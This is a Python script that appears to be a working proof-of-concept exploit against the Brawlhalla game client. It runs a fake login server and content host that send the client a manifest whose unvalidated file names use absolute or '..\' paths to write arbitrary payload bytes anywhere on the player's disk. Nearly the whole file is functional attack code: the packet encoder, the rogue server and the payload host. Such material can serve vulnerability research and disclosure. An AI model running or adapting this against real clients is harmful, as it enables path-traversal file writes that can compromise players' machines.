#!/usr/bin/env python3
"""Brawlhalla user-server + content-host.

The client is pointed here with `Brawlhalla.exe -h <host> -p <port>`.

On connect the client sends CLIENT_SERVER_TCP_HANDSHAKE (178) and LOGIN_VERSION
(30).  We answer with LOGIN_CHALLENGE (12000) and LOGIN_UPDATES (12003).  12003
is a bitstream: one bool (`has update`), then a 16-bit length-prefixed string --
the URL of a JSON manifest.

The client GETs that manifest and then GETs every `files[].url`, saving the
bytes to `applicationStorageDirectory/AdditionalContent/<files[].name>`.  The
name is passed to `File.resolvePath` unvalidated, so an absolute path (or
`..\\`) escapes the content directory.

This script serves:
  /manifest   JSON manifest, one entry writing <payload> to <target>
  /payload    the payload bytes

Only loopback use is intended; the demo runner starts and stops it.
"""
import argparse
import http.server
import json
import os
import socket
import struct
import sys
import threading
import time

LOG_LOCK = threading.Lock()
LOGFILE = None


def log(msg):
    line = '[%s] %s' % (time.strftime('%H:%M:%S'), msg)
    with LOG_LOCK:
        print(line, flush=True)
        if LOGFILE:
            with open(LOGFILE, 'a', encoding='utf-8') as fh:
                fh.write(line + '\n')


# ------------------------------------------------------------------ bitstream

class BitWriter:
    """MSB-first bit writer matching the client's flash ByteArray stream."""

    def __init__(self):
        self.bits = []

    def u(self, nbits, value):
        for i in range(nbits - 1, -1, -1):
            self.bits.append((value >> i) & 1)

    def boolean(self, value):
        self.u(1, 1 if value else 0)

    def string(self, text):
        data = text.encode('utf-8')
        self.u(16, len(data))
        for byte in data:
            self.u(8, byte)

    def tobytes(self):
        out = bytearray((len(self.bits) + 7) // 8)
        for i, bit in enumerate(self.bits):
            if bit:
                out[i >> 3] |= 1 << (7 - (i & 7))
        return bytes(out)


def frame(ptype, payload=b''):
    return struct.pack('>HH', ptype, len(payload)) + payload


def pkt_login_updates(url):
    """12003: bool hasUpdate, string manifestUrl."""
    w = BitWriter()
    w.boolean(True)
    w.string(url)
    return frame(12003, w.tobytes())


def pkt_challenge(text):
    """12000: string challenge."""
    w = BitWriter()
    w.string(text)
    return frame(12000, w.tobytes())


# ------------------------------------------------------------------- net glue

STATE = {
    'targets': [],
    'payload_path': None,
    'manifest_url': None,
    'game_version': 11011,
    'stage': 'Required',
    'served': 0,
    'manifest_hits': 0,
    'clients': 0,
}


class UserServer(threading.Thread):
    daemon = True

    def __init__(self, host, port):
        super().__init__()
        self.host = host
        self.port = port
        self.sock = None

    def run(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((self.host, self.port))
        self.sock.listen(8)
        log('user server listening on tcp/%d' % self.port)
        while True:
            conn, peer = self.sock.accept()
            STATE['clients'] += 1
            threading.Thread(target=self.handle, args=(conn, peer), daemon=True).start()

    def handle(self, conn, peer):
        log('client connected from %s:%d' % peer)
        buf = b''
        try:
            while True:
                chunk = conn.recv(65536)
                if not chunk:
                    break
                buf += chunk
                while len(buf) >= 4:
                    ptype, plen = struct.unpack('>HH', buf[:4])
                    off = 4
                    sender = None
                    if ptype & 0x8000:
                        if len(buf) < 8:
                            break
                        sender = struct.unpack('>I', buf[4:8])[0]
                        off = 8
                        ptype &= 0x7fff
                    if len(buf) < off + plen:
                        break
                    payload = buf[off:off + plen]
                    buf = buf[off + plen:]
                    self.on_packet(conn, ptype, payload, sender)
        except OSError as exc:
            log('socket error: %s' % exc)
        finally:
            try:
                conn.close()
            except OSError:
                pass
            log('connection closed')

    def on_packet(self, conn, ptype, payload, sender):
        log('<- type=%d len=%d sender=%s %s' % (ptype, len(payload), sender, payload[:48].hex()))
        if ptype == 178:
            text = payload[2:].decode('latin-1', 'replace')
            log('   handshake: %r' % text)
        elif ptype == 30:
            log('   LOGIN_VERSION')
            if not STATE['no_challenge']:
                conn.sendall(pkt_challenge('A' * 16))
                log('-> 12000 LOGIN_CHALLENGE')
            conn.sendall(pkt_login_updates(STATE['manifest_url']))
            log('-> 12003 LOGIN_UPDATES url=%s' % STATE['manifest_url'])


class ContentHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass

    def do_GET(self):
        if self.path.startswith('/manifest'):
            STATE['manifest_hits'] += 1
            url = 'http://%s:%d/payload' % (STATE['advertise_host'], STATE['http_port'])
            body = json.dumps({
                'gameVersion': STATE['game_version'],
                'replayVersion': 1,
                'files': [{'name': t, 'url': url, 'stage': STATE['stage']}
                          for t in STATE['targets']],
            }).encode()
            log('http GET /manifest -> %s' % body.decode())
            ctype = 'application/json'
        elif self.path.startswith('/payload'):
            with open(STATE['payload_path'], 'rb') as fh:
                body = fh.read()
            STATE['served'] += 1
            log('http GET /payload -> %d bytes' % len(body))
            ctype = 'application/octet-stream'
        else:
            self.send_response(404)
            self.end_headers()
            return
        self.send_response(200)
        self.send_header('Content-Type', ctype)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)


def main():
    global LOGFILE
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--target', action='append', dest='targets', required=False,
                    help='path the client writes to (repeatable; absolute or "..\\" relative)')
    ap.add_argument('--payload', required=False, help='file whose bytes are delivered')
    ap.add_argument('--port', type=int, default=23001)
    ap.add_argument('--http-port', type=int, default=8080)
    ap.add_argument('--listen', default='0.0.0.0')
    ap.add_argument('--advertise-host', default='127.0.0.1')
    ap.add_argument('--game-version', type=int, default=11011)
    ap.add_argument('--stage', default='Required')
    ap.add_argument('--log', default='host.log')
    ap.add_argument('--no-challenge', action='store_true',
                    help='send only 12003, not 12000 first')
    ap.add_argument('--servers-only', action='store_true',
                    help='do not require --target/--payload (for manual testing)')
    a = ap.parse_args()

    LOGFILE = a.log
    STATE['advertise_host'] = a.advertise_host
    STATE['http_port'] = a.http_port
    STATE['game_version'] = a.game_version
    STATE['stage'] = a.stage
    STATE['no_challenge'] = a.no_challenge
    STATE['targets'] = a.targets or ['probe.txt']
    STATE['payload_path'] = a.payload
    STATE['manifest_url'] = 'http://%s:%d/manifest' % (a.advertise_host, a.http_port)

    if not a.servers_only:
        if not a.payload or not os.path.isfile(a.payload):
            ap.error('--payload must be an existing file')
        if not a.targets:
            ap.error('--target is required')

    log('manifest url : %s' % STATE['manifest_url'])
    for t in STATE['targets']:
        log('target       : %s' % t)
    log('payload      : %s' % STATE['payload_path'])

    threading.Thread(target=UserServer(a.listen, a.port).run, daemon=True).start()
    http.server.ThreadingHTTPServer.allow_reuse_address = True
    httpd = http.server.ThreadingHTTPServer((a.listen, a.http_port), ContentHandler)
    log('content host on tcp/%d' % a.http_port)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()

    try:
        while True:
            time.sleep(0.5)
    except KeyboardInterrupt:
        log('stopping')


if __name__ == '__main__':
    main()
